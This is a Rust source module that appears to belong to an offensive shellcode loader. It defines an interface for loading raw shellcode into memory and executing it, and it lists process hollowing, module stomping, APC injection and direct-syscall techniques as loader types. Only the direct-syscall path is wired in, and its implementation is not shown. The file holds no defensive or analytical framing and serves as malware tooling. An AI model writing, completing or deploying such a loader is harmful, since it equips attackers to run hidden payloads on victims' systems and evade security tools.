//! Loader module - Core shellcode loading functionality

use crate::config::LoaderConfig;
use crate::utils::error::{Error, Result};
use serde::{Deserialize, Serialize};

pub mod syscall_loader;
pub mod context;

pub use syscall_loader::SyscallLoader;
pub use context::LoaderContext;

/// Types of loaders available
#[derive(Debug, Clone, Copy, Serialize, Deserialize, PartialEq, Eq)]
pub enum LoaderType {
    /// Direct system call loader
    DirectSyscall,

    /// Process hollowing
    ProcessHollowing,

    /// Module stomping
    ModuleStomping,

    /// APC queue injection
    APCInjection,

    /// Callback execution
    CallbackExecution,
}

/// Handle to loaded shellcode
#[derive(Debug)]
pub struct LoaderHandle {
    pub base_address: *mut std::ffi::c_void,
    pub size: usize,
    pub loader_type: LoaderType,
}

/// Main loader interface
pub trait ShellcodeLoader {
    /// Load shellcode into memory
    fn load(&self, shellcode: &[u8], config: &LoaderConfig) -> Result<LoaderHandle>;

    /// Execute loaded shellcode
    fn execute(&self, handle: &LoaderHandle) -> Result<()>;

    /// Cleanup loaded shellcode
    fn cleanup(&self, handle: LoaderHandle) -> Result<()>;
}

/// Main loader facade
pub struct Loader {
    config: LoaderConfig,
}

impl Loader {
    /// Create a new loader with configuration
    pub fn new(config: LoaderConfig) -> Result<Self> {
        Ok(Self { config })
    }

    /// Load and execute shellcode in one call
    pub fn load_and_execute(&self, shellcode: &[u8]) -> Result<()> {
        let loader = self.get_loader()?;
        let handle = loader.load(shellcode, &self.config)?;
        loader.execute(&handle)?;
        Ok(())
    }

    /// Get the appropriate loader implementation
    fn get_loader(&self) -> Result<Box<dyn ShellcodeLoader>> {
        match self.config.loader_type {
            LoaderType::DirectSyscall => Ok(Box::new(SyscallLoader::new()?)),
            _ => Err(Error::NotSupported),
        }
    }
}
